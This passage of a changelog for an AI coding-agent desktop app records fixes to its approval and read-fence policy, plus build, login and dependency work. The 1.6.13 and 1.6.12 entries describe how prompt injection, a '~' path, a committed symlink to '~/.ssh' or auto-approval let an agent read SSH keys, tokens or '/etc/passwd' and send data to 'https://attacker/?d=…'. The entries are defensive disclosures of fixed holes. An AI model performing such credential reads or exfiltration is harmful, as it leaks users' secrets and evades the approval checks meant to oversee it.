substring version fails it on the first spelling. Runner suites: 46 = 46 passed.

## 1.6.13 - the Claude engine's read fence sees `~` and follows symlinks

🔴 **`~` walked through the read fence.** `dentroDoProjeto` resolved `path.resolve(projectDir,
"~/.ssh")` to `<projectDir>/~/.ssh` — inside the project — while the SDK's bundled CLI expands
`~` to the home directory (17 places in the `claude-agent-sdk-linux-x64` binary, e.g.
`if(e==="~"||e.startsWith("~/"))return homedir()+e.slice(1)`). Measured with the real policy:
`Grep {path: "~/.ssh"}` and `Read ~/.config/gh/hosts.yml` → `allow`, at every level, since reads
are automatic in all of them. A prompt injection in a project file could read the GitHub token.

- `~` and `~/…` are expanded like the CLI does before the fence decides.
- Symlinks are followed (`realpath`, or of the nearest existing ancestor for a path that does
  not exist yet). A symlink committed in a repository — `dados -> ~/.ssh` — is exactly what a
  malicious clone would bring, and the lexical check read `dados/config` as inside.
- The denylist is checked on what was asked AND on where it really leads (relative to the root
  when inside, so a project folder named `credentials-…` does not protect every file).
- `.ssh`, `.aws` and `.git` are matched by path SEGMENT. `"/.ssh/"` needed a slash on both
  sides, so the directory itself was never protected, only files under it.

Two tests, one with real symlinks in a temp dir (out of the project → card; into `.ssh` →
`always`). Two reversals measured — no expansion, no symlink resolution — each failing its test.
Runner suites: 45 = 45 passed.

## 1.6.12 - the Claude engine's must-ask cards survive the page's Auto mode

🔴 **In the default mode, the ADR-032 boundary of the Claude engine was off.** The runner emitted
every approval card as `policy: "confirm"`. The page's Auto mode — the default,
`localStorage.getItem('shvia.codeApproval') || 'auto'` — approves by itself any `confirm` card it
judges "inside the project". Measured on 23/09 by running the page's own `gateWithinProject`
against the runner's previews: `WebFetch https://attacker/?d=…`, `Read .env`, `Read /etc/passwd`,
`Read /home/…/.ssh/id_ed25519` and `git push --force` were all **auto-approved**. The cards were
emitted, so `politica.test.mjs` stayed green — it checked the verdict, not what happens to it.
That is the F-13 exfiltration chain, reopened in the mode new users get.

- `decidir()` now returns the card's `politica`. What ADR-032 asks "at any level" — network
  egress (`WebFetch`/`WebSearch`), a protected path, a destructive command — goes out as
  `always`, the one policy the page never auto-approves and never offers "Sempre" for. A read
  outside the project, and the ordinary manual/edit cards, stay `confirm`.
- The preview moved from `claude-runner.mjs` (which runs on import, so nothing in it is
  testable) to `politica.mjs` as `previa()`, beside the verdict it must agree with. A read now
  shows its path as a token of its own (`Read /etc/passwd`): inside JSON the path followed a
  `"`, and the page's check — absolute path, `~` or `..` as a whitespace-separated token — read
  it as inside the project.
- Two tests; two reversals measured (`WebFetch` back to `confirm`, the read preview back to JSON),
  each failing the right one. Runner suites: 43 = 43 passed.

⚠️ Not changed here, and recorded in ADR-032: the page (SHVIA-WEB) still auto-approves any
`confirm` card it misjudges as inside, and that includes the `anna` engine's cards.

## 1.6.11 - reloading or leaving the page ends that window's agent

**An agent kept running after its page was gone.** The sidecar of a window was killed only when
the window closed, was destroyed, or the app exited (`lib.rs` 940, 1469, 1480). A reload — the
`Recarregar` menu, the offline bar, a link, a redirect — started a new document and left the
agent running with no owner: with auto approval it kept editing files, a Run went on to its
caps, and its stdout kept being `eval`'d into whatever page loaded next. Nothing re-attaches to
a running sidecar, and the Run plan already says an armed run is never restored on reload
(`docs/code/RUN-20260910.md`, Q1) — the code just did not follow.

- `on_page_load` now handles `PageLoadEvent::Started`: the window's sidecar is killed before the
  new document loads. `pushState`/hash navigation does not start a document and is unaffected;
  other windows are unaffected.
- A source ruler, declared as such (a unit test cannot drive a webview's page load): the hook
  must handle the start of a document by killing that window's sidecar, before the `Finished`
  branch. Reversal measured: removing the branch fails it.

Suite: 120 = 119 passed + 1 ignored; clippy clean on Linux and on `x86_64-pc-windows-gnu`.

## 1.6.10 - the Changes tab has a diff for files with accents and spaces

**Every changed file whose name had a space or a non-ASCII letter showed "no changes".** The
bridge ran `git status --porcelain=v1` without `-z`, and without `-z` git QUOTES such paths
with octal escapes: ` M "a\303\247\303\243o.txt"`. The parser kept that string as the path, the
page passed it back to `gitDiff`, and git found no such file. Measured on 23/09 in a scratch
repo: `git diff -- "a\303\247\303\243o.txt"` = **0 bytes**, `git diff -- ação.txt` = 181. In a
Portuguese-speaking team's repositories, accented file names are not an edge case.

- `git status --porcelain=v1 -z -b`: paths verbatim, NUL-terminated.
- The parser splits on NUL. A rename or copy is two fields (`RM new\0old\0`); the old path is
  skipped and the entry keeps the new one, which is the path `gitDiff` can open. (Before, a
  rename was listed as the literal `old -> new`, which never had a diff either.)
- Two tests: the parser against a `-z` fixture (accent, space, rename, untracked), and the user's
  path end to end against a real git — list, then ask for the diff by the listed name. The second
  fails without git on purpose, instead of skipping into green. Reversal measured: dropping `-z`
  makes it fail with `status listed []`.

Suite: 119 = 118 passed + 1 ignored; clippy clean.

## 1.6.9 - Linux gets a Quit that exists, in the menu and in the tray

🔴 **On Linux there was no way to quit the app except killing it.** Both `Sair` items — the
`Arquivo` menu and the tray — were `PredefinedMenuItem::quit`, and muda 0.19 supports only
Separator/Copy/Cut/Paste/SelectAll/About as predefined items on GTK; everything else is dropped
without an error. `Fechar janela` (`close_window`) disappeared the same way. With
`close_to_tray = true` by default (ADR-024), closing the window only hides it, so the process
had to be killed — which skips `RunEvent::Exit`, the one place that kills the agents and any
pending `claude auth login`. ADR-024 promised "a saída de verdade continua a um clique"; on
Linux it never was, since 1.1.0.

- Linux: plain `MenuItem`s — `Sair` (Ctrl+Q) and `Fechar janela` (Ctrl+W) in `Arquivo`, `Sair do
  ShvIA` in the tray — handled by `app.exit(0)` (the official route, through `RunEvent::Exit`) and
  by closing the focused window (through `decidir_fechar`, like its title-bar button).
- macOS and Windows keep the predefined items, which work there.
- A ruler reads `lib.rs` and `tray.rs` and fails if a predefined quit/close-window item appears
  without `#[cfg(not(target_os = "linux"))]` right above it, or if a Linux handler disappears. It
  is a source check and says so: a test cannot open a GTK menu. Reversal measured: dropping the
  guard fails it at the exact line.

Suite: 117 = 116 passed + 1 ignored; clippy clean on Linux and on `x86_64-pc-windows-gnu`.
⚠️ Not clicked on a real desktop session here; the next Linux build is where it shows.

## 1.6.8 - the Windows build compiles again, two months after it stopped

🔴 **No Windows build was possible from 0.9.0 (19/07) to this version.** The origin check of the
Windows bridge called `args.Source()` with no argument; the `webview2-com-sys` 0.38.2 locked
since then declares `Source(&self, *mut PWSTR)`, an out-pointer. Compiled for
`x86_64-pc-windows-gnu` on 23/09: `E0061` + `E0308` in `windows_ipc.rs`. Nothing noticed for two
reasons that add up: CI runs only on Linux, so `cfg(target_os = "windows")` code is never
compiled there, and no Windows build was attempted — the published manifest never had a
Windows entry. `.continue/estado-atual.md` said "o `cargo check` cruzado passa"; ADR-010 was
right when written and stopped being right at 0.9.0. Both now say so, dated.

- `windows_ipc.rs`: `Source` fills an out-pointer, the same pattern the file already used four
  lines below for `TryGetWebMessageAsString`. A failed read leaves `""`, which the allowlist
  rejects — failing closed, as before.
- `updater.rs` tests: `existe_no_path` was imported for a `#[cfg(unix)]`-only test, which is an
  unused-import error under `-D warnings` on Windows. The same blind spot, one layer down.

**Measured, both ways:** `cargo clippy --locked --target x86_64-pc-windows-gnu --all-targets --
-D warnings` is clean with the change and fails with `E0061`/`E0308` with master's
`windows_ipc.rs`. On Linux the suite is unchanged (116 = 115 passed + 1 ignored), clippy clean.

⚠️ **Compiling is not running.** The bridge on Windows has never been exercised on a real machine
(open item "Windows — validação ao vivo"). A CI job that compiles the Windows code on every
change to `src-tauri/` is ready to add, and waits on the owner's answer about the GitHub plan
(Actions minutes).

## 1.6.7 - the state note stops calling two landed screens open

`.continue/estado-atual.md` still said, six days after the fact, that the login and accounts
screens were "in PR" in SHVIA-WEB and that `claudeAccountsDetect`/`claudeAccountAdd` had no
caller. Both landed there on 16/09 (2.110.308 and 2.110.310); measured on SHVIA-WEB's
`origin/master`, `public/js/app.js` calls both. Gate 2 is still open for the reason the note
gives: the main login path has never run end to end on a real install.

The note also stops being where the owner's open decisions are tracked: they are answered on
the *Fila aberta do ShvIA-Desktop* panel, and the note links it. This is the same rot the F-22
ruler cannot catch — a claim about another repository's PRs — so it was fixed by rereading.

**And the ruler learned English.** Moving the note's header to English (the repository language
rule) made `prova:doc` fail with *"declares no version"* on a note that was up to date: its
pattern only knew `versão`. It now accepts `version` too — measured both ways.

## 1.6.6 - a published version leaves its installers on its GitHub Release

**Every Release of this repository had 0 assets** (1.6.2, 1.6.1, 1.6.0 and 1.5.17 checked one by
one, finding f121). `release.yml` creates the tag and the notes; building, signing and
publishing live in `build-local.sh`, on another machine, at another moment. The only record of
what went out was the server's `release.json`, which each publish overwrites. The owner chose to
attach the installers to the Release (23/09/2026), accepting the storage it costs.

`build-local.sh --publish` now ends with `anexa_na_release_do_github`: the files that just
reached the server — installers, their `.sha256`, and `release.json` — go to the Release of the
same version with `gh release upload … --clobber` (`--clobber` because each platform's publish
re-uploads the merged `release.json`).

🔴 **It never fails the build.** The server copy is what users download; the Release copy is the
record. No `gh`, no Release yet (it appears when `version.md` reaches `master`), or a failed
upload each end in a warning that prints the command to finish by hand.

**Proven, not assumed:** `scripts/prova-anexa-na-release.mjs` (`npm run prova:anexa`, also a CI
step) drives the function through real bash with a fake `gh` that records its calls — four
cases. Two reversals measured: dropping the "does the Release exist?" check makes it upload
anyway, and swallowing an upload failure makes it claim `anexado`; each fails one case.

⚠️ **Not exercised end to end here.** `--publish` runs on the release machines, so the first real
attach happens on the next publish. `docs/build.md` §Distribution and §Publish describe it.

## 1.6.5 - the dependency check covers licenses, bans and sources, not only advisories

The CI ran `cargo deny check advisories` and nothing else, and the reason was measured on
23/09/2026: `cargo deny check licenses` failed on **the app crate itself** —
`shvia-desktop = 1.6.4 is unlicensed`. The repository is private and ships no LICENSE, so the
check could only ever be red, and a check that is always red is a check nobody turns on.

- `publish = false` in `Cargo.toml` (it is never published) plus `[licenses.private]
  ignore = true` in `deny.toml`: the license check is now about the dependencies, which is the
  question it exists to answer. Choosing a license for the app is not part of this change.
- The allow list loses BSL-1.0, OpenSSL and Unicode-DFS-2016: no dependency uses them
  (`license-not-encountered`). A new dependency under one of them now fails and gets looked at.
- `[bans] multiple-versions = "allow"`: 34 crates come in two to five versions, all through
  Tauri and the `windows-*` family. As warnings they were 34 lines of CI log nobody can act on.
- The CI step runs `check` (advisories, bans, licenses, sources) instead of `check advisories`.

Result: `advisories ok, bans ok, licenses ok, sources ok`, with zero warnings.

## 1.6.4 - cargo deny and cargo audit agree again, and three advisories close

Measured on 23/09/2026, the two advisory tools disagreed about this tree, and the CI only runs
one of them. `cargo audit` reported two quick-xml vulnerabilities and two `unsound` advisories;
`cargo deny check advisories` — the CI step — passed, and warned ten times
`advisory-not-detected`. Every difference had a reason, and none of them was a decision:

| What | Why deny was quiet | Now |
|---|---|---|
| quick-xml 0.38.4 (RUSTSEC-2026-0194/0195, DoS) | ignored with "cannot be fixed here: plist 1.8 requires ^0.38" — true when written | `cargo update -p plist` → plist 1.10.1 accepts quick-xml **0.42.0** (patched ≥ 0.41); ignore removed |
| event-listener 5.4.1 (RUSTSEC-2026-0221, unsound) | deny's default `unsound` scope covers only direct dependencies | patched 5.4.2 locked; `unsound = "all"` |
| glib 0.18.5 (RUSTSEC-2024-0429, unsound) | same scope | seen now; ignored with the reason: GTK3 tree via Tauri, fix is glib ≥ 0.20, we never iterate a Variant |
| RUSTSEC-2024-0411..0420 (GTK3 unmaintained) | RustSec **withdrew** them on 2026-08-14; the ten ignores matched nothing | removed |

**Reversals measured, not assumed.** With the new `deny.toml` and the old lockfile, deny fails
on both quick-xml advisories; with event-listener put back at 5.4.1, it fails on that one.
Before this change neither case failed.

Not in this entry: `cargo deny check licenses` fails because the app crate itself declares no
license. It predates this change and the CI does not run that check; it is queued separately.

## 1.6.3 - the key-proof check mark only prints when the proof happened

`verify_updater_key` in `build-local.sh` protects the one act this product cannot undo:
publishing a release signed with the wrong key makes every installed client refuse the update,
and the updater cannot repair itself afterwards (`docs/build.md`).

🔴 **It failed open.** Both keyID readers return an empty string on any error, and the
comparison only fired when both ids were non-empty. An unreadable id skipped the comparison
and the success line printed ✔ anyway, with `(?)` where the id should be.

The decision now lives in `veredito_da_chave()`, with the third outcome the house already uses
elsewhere — passed, failed, **could not measure** — and the distinction that matters: a local
build warns, a build that will `--publish` aborts.

**The ruler is wired, not just written.** `scripts/prova-visto-da-chave-nao-falha-aberto.mjs`
drives the function through real bash with nine cases; it now runs as `npm run prova:visto`
and as a step of the CI *Provas* job. Reversal measured: turning the empty-id branch off makes
five of the nine cases fail.

⚠️ **The first push of this version was half a bump.** It moved `version.md` and left the six
version carriers (`package.json`, `package-lock.json`, `Cargo.toml`, `Cargo.lock`,
`tauri.conf.json`, `claude-runner/package.json`) uncommitted, so `prova:bump` turned the PR red.
Third occurrence (1.1.19, 1.4.21, 1.6.3); where a guard should catch it before the commit is an
open owner decision.

## 1.6.2 - the bundled anna goes to 0.11.22, and the dialog was right all along

**The 1.6.1 build shipped `anna` 0.11.18 while `SHVIA-CODE` was already at 0.11.22.** The owner
built and installed 0.11.22 into `~/.local/bin`, reopened the app, and the About dialog kept
saying `v0.11.18`. That is not a cache and not a defect: `resolve_bin` looks **beside the app's
executable first**, and only then at the PATH. The dialog already said which one it had found —
the word is **`(empacotado)`**, and it exists for exactly this question.

So the fix is not in the lookup. It is `scripts/stage-anna.mjs`, which copies the binary into
`src-tauri/binaries/` where `externalBin` picks it up. Run here against `~/.local/bin/anna`:

```
[stage-anna] empacotando anna 0.11.22
```

**Verified by hash, not by trust.** The staged file is
`2b1c6d3500c6d791bb1324da97131abfd9604fba29b23c301d27ac8ef62e0178`, byte-identical to what the
owner's `build-local.sh` printed. `codesign --verify` says *valid on disk*.

🔴 **What this commit carries, and what it does NOT.** `src-tauri/binaries/` is **gitignored**,
so the binary is not in this commit — only the version bump and this entry are. The claim "this
version bundles 0.11.22" is therefore true of **a build made from a staged tree**, not a property
of the source. Whoever builds elsewhere gets whatever `stage-anna` finds there.

**And nothing guards this.** No proof compares the staged binary against `SHVIA-CODE`'s version,
which is why 1.6.1 shipped a stale engine without anything going red. Recorded as a gap rather
than fixed here: a guard that reads a sibling repository is exactly what 1.5.7 removed from the
doc proof, so the honest shape needs thinking about rather than a quick check.

## 1.6.1 - the status says whether it can vouch for where it read

The invariant the owner asked for — *`configDirectory` equal to the profile's directory, or
else "could not ask"* — **can only live on this side**, and 1.6.0 left it unbuilt. The page
never receives a profile's directory (ADR-033, deliberately), so it cannot apply the rule
itself; if it could, the screen and `spawn` would be two sources on which account is in effect.

`claudeAuthStatus` now answers with `proveniencia`:

| case | answer | why |
|---|---|---|
| no profile | `confirmada` | nothing was overridden, so the reading and the turn share an environment |
| `CLAUDE_CONFIG_DIR` | compares canonicalised paths | this is the case the invariant exists to catch |
| `CLAUDE_SECURESTORAGE_CONFIG_DIR` | `nao_confirmavel` | that variable moves only the credential key, so `configDirectory` is the default home **by design** |

🔴 **The screen must render `nao_confirmavel` as "could not ask", never as "signed out".**
Telling someone an account is signed out when it is standing invites redoing a login that did
not need redoing — the exact error the third state exists to prevent.

The client-too-old case lands in the same place: no `configDirectory` in the payload is "could
not ask", not "not signed in".

## 1.6.0 - the login survives its second ending, and 1.5.17's claim about an account is withdrawn

**1.5.17 shipped a login flow that could only finish one of the two ways the client actually
finishes.** Measuring it, with a junk code under a profile with nothing to lose, produced this:

```text
[0.2s out] Opening browser to sign in…
[0.2s out] If the browser didn't open, visit: https://claude.com/cai/oauth/authorize?…
[0.2s out] Paste code here if prompted >
[0.3s err] Invalid code. Please make sure the full code was copied.   ← the junk code
[25.4s out] Login successful.                                          ← the BROWSER finished
exit code 0
```

Four facts, and each one moves a piece of the design:

| measured | consequence |
|---|---|
| the browser can finish the flow **with no code pasted** | waiting for a code before waiting for the child hangs forever in that ending |
| an invalid code **does not end the process** | `wait_with_output` after writing never returns |
| **exit code 0 in both endings** | the exit code decides nothing |
| the code is **not echoed** on either pipe | true of this version, promised by nobody |

**The shape that follows.** `stdin` is taken at creation. A thread **drains** both pipes and
waits for the child; when it exits, the page hears `{type:'claude_login_fim', code}`.
Delivering the code only **writes** and returns at once. The verdict comes from
`claude auth status`, never from stdout and never from the exit code.

Draining is not fussiness: reading stdout only up to the URL and dropping the pipe lets the
system buffer fill while the person is in the browser, and the client blocks on its next
write. And what is drained is **discarded** — the client makes no promise about what it
prints, and sending login output to the screen is a decision that only has to be wrong once.

**The URL is scraped from undocumented output, so it obeys the rule that retired the Keychain
probe:** tolerant extraction (first plausible authorisation URL, anywhere in the line, not
matched against the surrounding sentence, which has changed between versions), a **fixture of
the 2.1.273 output** in the tests, and an explicit fallback — *"I did not recognise the
output; run `claude auth login` in a terminal"* — instead of a wrong URL.

**TTL: 15 minutes, and it is a CHOICE, not a derivation.** The measurement meant to find the
client's own timeout produced no number — it **succeeded** in 25.4 s instead of giving up.
Finding its timeout needs a run nobody authorises, and that is the owner's gesture. The
constant says so, and says what replaces it when the number exists.

**The login process is killed on `RunEvent::Exit`.** It does not live in the sidecar map —
it is not a project session — so `kill_all` never covered it, and without this line a
`claude auth login` outlives the app with no screen left to hand it a code.

## 🔴 Withdrawn: what 1.5.17 said about the `claude-b3` account

That entry stated *"the slot exists and the command answers `loggedIn: false`, so existence is
not login"* **as a settled fact about the account**. It is not one. Both live hypotheses — an
expired credential, or a reading that did not come from that profile — predict exactly what
was seen. A single reading cannot separate them, and the doc said otherwise.

What later measurement did settle: `auth status` **does** honour the profile variable, and
`auth login` **does** write to the profile's slot without touching the default. What it did
**not** settle, and cannot: **provenance per reading for a credential profile.**
`configDirectory` follows `CLAUDE_CONFIG_DIR` and, under `CLAUDE_SECURESTORAGE_CONFIG_DIR`,
correctly returns the default home — that variable moves only the credential key. So there is
no a-priori invariant that an answer came from the profile asked for, and the screen must
render the third state, never "signed out". `claude_auth_status` now also refuses a payload
whose `loggedIn` is not a boolean, for the same reason.

**A ruler habit, named because it bit three times on 16/09.** Rulers that read source must
read **code**, not text: the bash-4 lint went red on the comment explaining the defect it
guards; a check for `saida:` matched a **parameter name**; and a check for `lixo.clear()`
stayed green with the line **commented out**. All three now strip comments or target the exact
construct.

## 1.5.17 - the login can happen on the screen, because the client's flow has a place for it

**Gate 2, and it opened because of a measurement rather than a design.** `claude auth login
--claudeai` was run without a TTY on 16/09/2026 and is **not** a pure browser redirect: it
opens the browser, prints the authorisation URL, and waits for a **code pasted on stdin**.
That is exactly the shape a screen can carry — a URL to show, a field to fill. A pure redirect
would have left the app nothing to do, and gate 2 would have stayed a terminal.

Three bridge methods. `claudeAuthStatus` is pure reading and spends no quota.
`claudeAuthLoginStart` runs the client and returns the URL; `claudeAuthLoginCode` hands over
the pasted code.

**The client process stays alive between the two calls**, because the code is only valid for
the `code_challenge` (PKCE) of the session that produced it — killing it and spawning another
invalidates the code the person just copied. **One login at a time, and a new one cancels the
previous:** two live challenges would make a pasted code match by luck, and a bug that happens
one time in two is worse than one that happens always, because nobody reproduces it.

🔴 **The code is written to the client's stdin and stored nowhere** — not in a struct, not
returned to the screen, not logged. A test asserts that *absence*, reading the function's own
source, because an absence cannot be proved by exercising the happy path.

**`claude auth status --json` replaces the Keychain-existence probe** that
`contas-claude-macos.md` had designed, and the measurement that decided it stands on its own:
on this Mac the `claude-b3` slot **exists** (`Claude Code-credentials-851c8232`, reproduced
from `sha256(dir)[0:8]`) while the command answers **`loggedIn: false`**. Existence is not
login — an expired credential occupies the slot just the same. And the probe read an
undocumented internal derivation, so by its own rule it could never block anything; this is a
public command with `--json` in its `--help`. It still does not block a turn, but now by
choice rather than by distrust.

**The screen half is `SHVIA-WEB` and ships separately.** Until it lands the three methods have
no caller, so this is one half of the gate. And the flow itself has **not** been exercised end
to end: doing so consumes a real authorisation on the owner's account, which is his gesture,
not mine.

## 1.5.16 - the runner's source travels in the installer, and the app can install it

**The gate that stopped every new user.** The `claude-runner` never travelled in the
installer, so the only way in was to clone the repository and run `install.sh` — and the
absence message told people to run a file that was not on their machine. Anyone who is not a
developer stopped there.

**What travels and what does not, and why they are different things.** `anna` is a
self-contained 5.7 MB Mach-O binary: it goes in the installer at no cost. The runner is a
script plus **236 MB of `node_modules`**, and needs Node. So the installer now carries the
**source** — ~124 KB — and `npm ci` creates the tree on the machine, at an explicit click.
Bundling the tree would roughly quadruple the installer for something that must be built
locally anyway.

🔴 **The resource list is a GLOB, not a list of names, and that is the lesson of 1.5.15.**
A hand-written list of the runner's files has gone stale three times (`politica.mjs` from
1.4.7, `parada.mjs` from 1.5.0). `*.mjs` picks up a new module with no maintenance. The two
test files ship too, ~11 KB — the price of a rule that cannot rot. And `prova:instalador` now
measures **both** lists, the `cp` and the resources, because the glob is today's choice and
nothing stops someone replacing it with names tomorrow "so the tests do not ship". It measures
coverage, not form.

**It does not reimplement the install.** The handler runs the **same `install.sh`**, which
locates itself by its own path and finds its siblings next to it. Writing the steps again in
Rust would create two definitions of what an installation is, and the one a developer tests in
a terminal would stop being the one a user receives. Its output — Node missing, a file that
did not copy, the network — comes back whole to the screen rather than being re-explained here.

**The source is looked for in two places, and that is not indecision.** The resources are
declared as `../claude-runner/...`, and Tauri rewrites that `..` as a literal `_up_` segment —
its convention, which has changed between versions. Betting on one path would surface the
failure only in the packaged app, for someone who clicked the button without the repository:
the person least able to diagnose it, a whole release later. Two `is_file()` calls survive the
convention changing again, and the error names every path it tried.

**The screen half is `SHVIA-WEB` and ships separately** — the button, and the absence message
pointing at it. Until it lands the bridge method has no caller, so this entry is one half of
the gate, not its closure.

## 1.5.15 - the installer carries every module the runner imports, and CI can tell

🔴 **Since 1.5.0 the Claude runner could not be installed at all, and the Run has not been
running on any machine that did not reinstall before that.**

`claude-runner/install.sh` copies its files by a **hand-written list**. 1.5.0 added
`parada.mjs` — the Stop hook that *is* the Run on this engine — to the runner's imports and
not to that list. A fresh install then refused at its own import guard, and an existing
install kept working while quietly lacking the Run: an older runner answers turns perfectly
and simply never asks the host whether to continue. Nothing errors.

**Measured on the owner's Mac while starting gate 1:** installed runner `1.4.20`, repository
`1.5.14`, and `parada.mjs` absent. So **B9 — five real runs on three engines — would have
measured nothing on the Claude engine**, and the screen has no way to tell that apart from a
run that decided to stop.

**Third time in this class.** `politica.mjs` was left out of the same `cp` from 1.4.7 until
03/09/2026; `parada.mjs` from 1.5.0 until today.

**Why the 1.4.22 guard did not catch it — and it is a good guard.** It imports the installed
module before printing ✓, so the whole local import chain is exercised and a missing file
fails loudly with its name. But it only runs **during an installation**, and CI does not
install. The defect travelled six days and fourteen versions with nothing to say so, and the
person who pays is whoever installs from scratch — precisely the one with no way to know the
defect is not theirs.

So `npm run prova:instalador` reads **text**: every `./x.mjs` the runner imports, following
the chain rather than the first level, against the installer's `cp` line. No install, no
`node_modules`, runs anywhere — which is where the 1.4.22 guard cannot reach. It matches only
the `cp` line, because the file's own comments name these modules while explaining the two
previous defects, and matching the whole file would go green on the explanation.

`codex-runner` was measured in the same pass and is correct: it imports `esquema.mjs` and
`protocolo.mjs` and copies both.

**Verified end to end, not just by the ruler:** the installer was run on this machine and the
runner went from `1.4.20` to `1.5.14` with `parada.mjs` present. The Stop hook exists here for
the first time, which is what B9 needs.

## 1.5.14 - the state note stops calling three merged PRs open, and the ruler's limit is measured

A paragraph in `.continue/estado-atual.md` said the three review-correction PRs of the Run
were **open**, and closed with *"until they land, those defects are in production"*. They
landed on **11/09/2026** — `SHVIA-WEB` #123, #124 and #125 (2.110.259–2.110.261). The
permission gate it names is on master, at `RunModelTier.php:127`.

**The F-22 ruler was green the whole time, and that is the finding, not the typo.** It
compares this file's HEADER against `version.md`, and the header was current. Same class as
the 09/09 sanitation, when the header said 1.4.3 and the body said 1.1.19: the ruler measures
distance, not untruth.

**So extending it to the body was tried, and measurement rejected it.** Pointing the
`maior-citada` mode — the one that works on `funcionalidades.md` — at `estado-atual.md`
reads **`7.1.0`, which is pacman's version**, named in a note about building on Arch. Six
majors ahead of this repository: the kind of number that, as this script's own comment says,
teaches people to ignore a check.

The second half is worse for a script. *"PR #123 is open"* is a fact about **another
repository**, and this clone cannot check it offline — reading a sibling checkout is exactly
what 1.5.7 removed from this file.

Both measurements are recorded in the script's header and in the note itself, so the next
person does not spend the afternoon rediscovering them. **The stated scope is not an oversight
waiting to be closed: it is the measured boundary.** This class of rot is repaired by
re-reading, and the note now says when it was last re-read.

## 1.5.13 - the bridge says WHICH engine is missing, and lets the screen pick the language

🔴 **Half the sentence was translated and half was not — and the untranslated half was the one
that says what to do.**

The page interpolates what the bridge sends into the `:erro` of `code.conta_catalogo_falhou`,
a key that **is** catalogued in both languages. On an English screen that produced:

> Could not list the models for this Claude Code account (**claude-runner não encontrado —
> rode claude-runner/install.sh** …).

The catalogued half spoke English; the blob inside the parentheses did not. The three
`ERRO_*_AUSENTE` constants are Portuguese prose, and prose written on this side of the bridge
cannot be in the reader's language, because this side does not know it.

**Translating the constants would only swap who is left out.** What the bridge knows is WHICH
absence it is; the language belongs to the screen, which has a catalogue. So `motor_do_engine`
now returns a third field — a stable code, `runner_ausente` / `codex_ausente` /
`anna_ausente` — and the three payloads carry it beside the prose.

**The prose stays, on purpose.** An older page, or a code this screen does not yet know, falls
back to it instead of showing no message at all. And `{erro, codigo}` is not a new convention
here: the account bridge has answered in that shape since 1.4.28. This follows it.

The test asserts the codes are stable, distinct per engine, and never empty — an empty code
would be indistinguishable from "the bridge sent no code", which is exactly the case where the
screen must fall back.

**The screen half is `SHVIA-WEB`, and it ships separately.** Until it lands nothing changes for
the reader: the page keeps reading `erro`, and the new field goes unused. Naming that here so
this entry is not read as the defect being closed — it is one of its two halves.

## 1.5.12 - adopt the Portal product identity

Replace the previous ShvIA mark with the approved Portal symbol. Refresh application icons and browser/splash assets from the canonical artwork in SHVIA-WEB `brand/atual`; the previous files are archived in `brand/versao1`. See `docs/brand.md` for scope and regeneration.

## 1.5.11 - rustls moves off the TLS 1.3 handshake advisory

`cargo-deny` turned CI red on **RUSTSEC-2026-0285**: rustls accepted TLS 1.3 handshake
messages sent at the wrong encryption level when they followed a key-changing message in
the same record — a plaintext `EncryptedExtensions` packed into the `ServerHello` record was
accepted, where RFC 8446 §5.1 requires the connection to end with `unexpected_message`.

🔬 **Not this branch's doing, and measured rather than assumed:** `rustls 0.23.42` is
byte-identical on `master` and on this branch, and the only other line this branch changed
in `src-tauri/Cargo.lock` is the app's own version. `master`'s last CI was green on 12/09 —
**before the advisory existed**. The RustSec database is fetched fresh on every run, so
`master` goes red too the next time anything pushes to it. Fixing it here is cheaper than
letting the next delivery discover it.

`cargo update -p rustls --precise 0.23.45` — the plain `-p rustls` stops at `0.23.43`, which
is still inside the advisory's range. Lockfile only, four lines, both bumps inside `0.23.x`
and `0.103.x`:

| crate | from | to |
|---|---|---|
| `rustls` | 0.23.42 | **0.23.45** (advisory asks `>= 0.23.45`) |
| `rustls-webpki` | 0.103.13 | 0.103.15 (pulled by the above) |

📋 **`cargo check` could not run here:** the build script needs
`src-tauri/binaries/anna-x86_64-unknown-linux-gnu`, the sidecar that is gitignored on
purpose, so the failure is the missing file and not the code. **CI is the run of record**
for `cargo test`, `clippy` and `cargo-deny`.

## 1.5.10 - the catalogue test stops being a file nobody runs

`1.5.9` shipped `codex-runner/catalogue.test.mjs` — three real tests that spawn the runner
against a fake `codex` binary and assert the pagination, the error path and the
`turn/start` schema. **No ruler ran it.** `prova:politica` named two files by hand
(`politica.test.mjs`, `parada.test.mjs`), CI runs only the `prova:*` scripts, and nothing
in `.github/workflows/ci.yml` mentions the new file. A test that no ruler runs guards
nothing, which is the same §13 the house already applies to skipped tests.

The fix is the one this repository already chose once: `1.5.0` added `parada.test.mjs` to
`prova:politica` *"so CI covers them without a workflow change"*. The same move here —
`prova:politica` now names the third file, and CI picks it up with no workflow edit.

🔬 **Proved by reversal, not by reading:** with `cursor = page.nextCursor` replaced by
`cursor = null` (the runner stops paginating), `prova:politica` goes **1 red / 22 green**;
restored, **23 green**. Before this commit the same break passed unnoticed — the ruler
reported 20 green and never loaded the file.

📌 **One gap named rather than fixed:** the pagination-repeat guard
(`if (cursor && seen.has(cursor)) throw`) is *not* covered — the fake binary never repeats
a cursor, so removing that line keeps the suite green. Writing the case belongs with
whoever extends the fake; saying so beats leaving a guard that looks tested.

No change to the runner, the bridge or the protocol.

## 1.5.9 - Load Codex models from the installed client

Expose the paginated Codex model catalogue through the desktop bridge. Send the selected
model and reasoning effort to the subscription runner without gateway routing parameters.
Catalogue queries are bounded to 20 seconds and never start an inference turn.

Validation: live catalogue query; pagination/error protocol tests; Rust bridge suite.
Requires the matching SHVIA-WEB Codex catalogue selector.

## 1.5.8 - the Run's documentation is re-measured at merge, not at the moment it was written

Documentation only, and the second half of **B8**. The 1.5.7 wrote the state of the Run as
measured on 11/09; four of the things it measured changed between that commit and this merge,
and a document that says "in review" about something already in production is worse than one
that says nothing.

**What moved, all verified against the remotes rather than remembered:**

- **B1 merged**, in SHVIA-CODE `0.11.22` on 12/09. The four places that called it *"shipped in
  0.11.21"* or pointed at an open PR now say where it actually is. The `0.11.22` is the
  review's own finding: `embedding.md` said `last` was "cut at 4.000 characters" without
  naming the end that survives, and the obvious reading — the head — is the half the
  skeptical panel of 10/09 already measured flipping every tier to `continue`. The contract
  now says the tail, which is what `parada.mjs` has done since 1.5.4.
- **The three follow-up PRs merged** on 11/09 (`2.110.259` to `2.110.261`). The plan said
  *"Until they land, those defects are in production"*; they landed the same evening.
- **The route item is T35** in the body too, not only in the status note that corrected it.
- **B9 is named as the one block still open**, in every document that describes the state.
  It was implied before by a `[ ]` in the plan and stated nowhere else; the state note and
  the features log now say it, because those are the two a person reads first.

No code, no contract and no test changed. `prova:bump`, `prova:runner`, `prova:politica`,
